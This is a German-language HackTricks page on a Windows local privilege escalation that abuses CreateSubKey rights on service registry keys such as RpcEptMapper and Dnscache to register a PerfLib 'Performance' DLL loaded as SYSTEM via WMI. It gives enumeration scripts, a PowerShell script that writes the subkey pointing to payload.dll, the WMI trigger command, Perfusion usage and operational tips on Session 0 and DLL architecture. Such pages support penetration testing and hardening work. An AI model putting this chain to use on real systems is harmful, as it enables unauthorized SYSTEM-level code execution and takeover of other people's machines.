# <span class="translation-source-anchor" id="appenddataaddsubdirectory-permission-over-service-registry"></span>AppendData-/AddSubdirectory-Berechtigung für die Dienstregistrierung

{{#include ../../banners/hacktricks-training.md}}

**Der ursprüngliche Beitrag ist** [**https://itm4n.github.io/windows-registry-rpceptmapper-eop/**](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="summary"></span>Zusammenfassung

Wenn Sie für einen Registrierungsschlüssel eines Dienstes nur über **`Create Subkey`** / **`AppendData/AddSubdirectory`** verfügen, ist das dennoch ein vielversprechender Ansatzpunkt für eine Rechteausweitung. Normalerweise können Sie **nicht** `ImagePath`, `ServiceDll` oder andere vorhandene Werte direkt überschreiben, aber möglicherweise können Sie dennoch einen untergeordneten Schlüssel **`Performance`** unter erstellen:

- **`HKLM\SYSTEM\CurrentControlSet\Services\RpcEptMapper`**
- **`HKLM\SYSTEM\CurrentControlSet\Services\Dnscache`**
- einem anderen Schlüssel **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** , für den Ihr Token über **`KEY_CREATE_SUB_KEY`** verfügt

Der Trick dabei ist, dass Windows das ältere Registrierungsmodell **PerfLib V1** weiterhin unterstützt. Wenn ein Dienst über einen Unterschlüssel **`Performance`** verfügt, kann Windows daraus eine DLL laden, wenn ein Leistungsindikator-Consumer Daten anfordert.

Laut der Microsoft-Dokumentation lautet die Mindesteintragung:<sup>[[1]](#references)</sup>

```text
HKLM\SYSTEM\CurrentControlSet\Services\<service>\Performance
  Library = C:\Path\payload.dll
  Open    = OpenPerfData
  Collect = CollectPerfData
  Close   = ClosePerfData
```

Die offensive Schlussfolgerung lautet also: **Verwerfen Sie einen Fund bei der Dienstregistrierung nicht, nur weil Sie lediglich `CreateSubKey` statt `SetValue` erhalten haben**.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="why-this-is-enough-for-code-execution"></span>Warum das für die Codeausführung ausreicht

Der Unterschlüssel `Performance` ist bei diesen Diensten standardmäßig normalerweise **nicht** vorhanden. Sie benötigen daher die Berechtigung **`KEY_CREATE_SUB_KEY`** . Sobald der Schlüssel vorhanden ist und `Library`/`Open`/`Collect`/`Close` enthält, kann jeder **Leistungsindikator-Consumer** das Laden der DLL auslösen.<sup>[[3]](#references)</sup>

Einige wichtige Details:

- Der Wert **`Library`** kann auf einen **vollständigen DLL-Pfad** verweisen.
- Die DLL muss **`OpenPerfData`**, **`CollectPerfData`** und **`ClosePerfData`** exportieren und `ERROR_SUCCESS` zurückgeben.
- Der Code wird im **Kontext des Consumers** ausgeführt, **nicht unbedingt im Prozess des verwundbaren Dienstes selbst**.
- Im klassischen Fall von `RpcEptMapper` / `Dnscache` kann eine **WMI-Leistungsabfrage** bewirken, dass **`wmiprvse.exe`** die DLL als **`NT AUTHORITY\SYSTEM`** lädt.

Deshalb wird dieser Ansatz bei der Triage leicht übersehen: Der übergeordnete Dienstschlüssel ist zwar nicht „vollständig beschreibbar“, lässt sich aber trotzdem für Angriffe ausnutzen.

## <span class="translation-source-anchor" id="quick-enumeration"></span>Schnelle Überprüfung

Manuelle Stichprobe mit **AccessChk**:

```bash
accesschk.exe -k -w hklm\system\currentcontrolset\services\rpceptmapper
accesschk.exe -k -w hklm\system\currentcontrolset\services\dnscache
```

PowerShell-Beispiel zum Suchen nach Principals mit geringen Berechtigungen, die für Dienstschlüssel über **`CreateSubKey`** verfügen:

```powershell
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $weak = (Get-Acl $_.PSPath).Access | Where-Object {
    $_.AccessControlType -eq 'Allow' -and
    ($_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::CreateSubKey) -eq [System.Security.AccessControl.RegistryRights]::CreateSubKey -and
    $_.IdentityReference -match 'Users|Authenticated Users|INTERACTIVE|Network Configuration Operators'
  }
  if ($weak) {
    [pscustomobject]@{Service=$_.PSChildName; Principals=($weak.IdentityReference -join ', '); Rights=($weak.RegistryRights -join '; ')}
  }
}
```

Nützliche Tools:

- **PrivescCheck**: `Get-ModifiableRegistryPath` wurde speziell entwickelt, um diese Art von Problemen aufzuspüren.<sup>[[3]](#references)</sup>
- **SharpUp**: `SharpUp.exe audit ModifiableServiceRegistryKeys`
- **Perfusion**: automatisiert das Ablegen der DLL, die Registrierung unter `Performance`, den WMI-Trigger, die Token-Duplizierung und die Bereinigung auf älteren, verwundbaren Zielsystemen (zum Beispiel: `Perfusion.exe -c cmd -i -k Dnscache`).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="abuse-flow"></span>Ablauf des Angriffs

Erstellen Sie den Unterschlüssel `Performance` und tragen Sie die erforderlichen Werte ein:<sup>[[3]](#references)</sup>

```powershell
$svc = 'RpcEptMapper' # or Dnscache / NetBT / another vulnerable service
$k = "HKLM:\SYSTEM\CurrentControlSet\Services\$svc\Performance"
New-Item $k -Force | Out-Null
New-ItemProperty $k -Name Library -Value "$pwd\payload.dll" -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Open -Value 'OpenPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Collect -Value 'CollectPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Close -Value 'ClosePerfData' -PropertyType String -Force | Out-Null
```

Lösen Sie dann einen **privilegierten** Performance-Consumer aus. Ein klassisches Beispiel ist eine WMI-Abfrage über `Win32_Perf*`-Klassen:<sup>[[3]](#references)</sup>

```powershell
powershell.exe -NoProfile -Command "Get-WmiObject -List | Where-Object { $_.Name -like 'Win32_Perf*' } | Out-Null"
```

Hinweise zum Betrieb:

- Das Starten von **`perfmon.exe`** ist hilfreich, um zu überprüfen, ob die Zählerregistrierung korrekt ist. Dabei wird die DLL jedoch in der Regel nur im **Kontext Ihres eigenen Benutzerkontos** geladen.
- Für eine tatsächliche LPE müssen Sie einen **privilegierten** Consumer wie **WMI** auslösen.
- Wenn Sie Ihren eigenen Exploit schreiben, erhalten Sie beim direkten Starten von `cmd.exe` innerhalb der DLL normalerweise eine Shell in **Sitzung 0**. `Perfusion` löst dieses Problem, indem es das privilegierte Token in einen Prozess dupliziert, der in der Sitzung des Angreifers angehalten erstellt wurde.<sup>[[4]](#references)</sup>
- Passen Sie die DLL-Architektur an den Ziel-Consumer an (**x64 auf x64-Systemen**).

## <span class="translation-source-anchor" id="version-notes--recent-developments"></span>Versionshinweise / aktuelle Entwicklungen

Historisch gesehen waren die integrierten schwach geschützten Schlüssel:<sup>[[4]](#references)</sup>

- **Windows 7 / Windows Server 2008 R2**: `RpcEptMapper` und `Dnscache`
- **Windows 8 / Windows-Server 2012**: `RpcEptMapper`

`Perfusion` weist darauf hin, dass die Updates vom **April 2021** den einfachen Ausnutzungsweg auf aktualisierten Systemen mit **Windows 8 / Windows Server 2012** beseitigten, während **Windows 7 / Windows Server 2008 R2** über **`Dnscache`** weiterhin ausnutzbar blieb.<sup>[[4]](#references)</sup>

Dieses Primitive ist **nicht nur von historischem Interesse**. Im **Januar 2025** schloss Microsoft eine damit verwandte AD-DS-Sicherheitslücke, durch die Mitglieder der Gruppe **`Network Configuration Operators`** Unterschlüssel unter **`Dnscache`** und **`NetBT`** erstellen konnten, und dieselbe Methode zur **Registrierung von DLLs für Performance-Zähler** hätte auf unterstützten Systemen dazu genutzt werden können, **SYSTEM** zu erreichen.<sup>[[2]](#references)</sup>

Die allgemeine Lehre für die Gegenwart lautet also: Wenn ein Prinzipal mit niedrigen Rechten über **`CreateSubKey`** für **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** verfügt, sollten Sie prüfen, ob ein untergeordneter Schlüssel **`Performance`** ausreicht, bevor Sie den Befund verwerfen.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Microsoft Learn – Erstellen des Performance-Schlüssels der Anwendung](https://learn.microsoft.com/en-us/windows/win32/perfctrs/creating-the-applications-performance-key)
- [2] [BirkeP – Sicherheitsanfälligkeit in Active Directory Domain Services durch Rechteausweitung (CVE-2025-21293)](https://birkep.github.io/posts/Windows-LPE/)
- [3] [itm4n – Unsichere Registrierungsberechtigungen des Windows-RpcEptMapper-Dienstes ermöglichen Rechteausweitung](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)
- [4] [itm4n – Perfusion (Exploit für die Sicherheitsanfälligkeit durch Berechtigungen des RpcEptMapper-Registrierungsschlüssels)](https://github.com/itm4n/Perfusion)

{{#include ../../banners/hacktricks-training.md}}
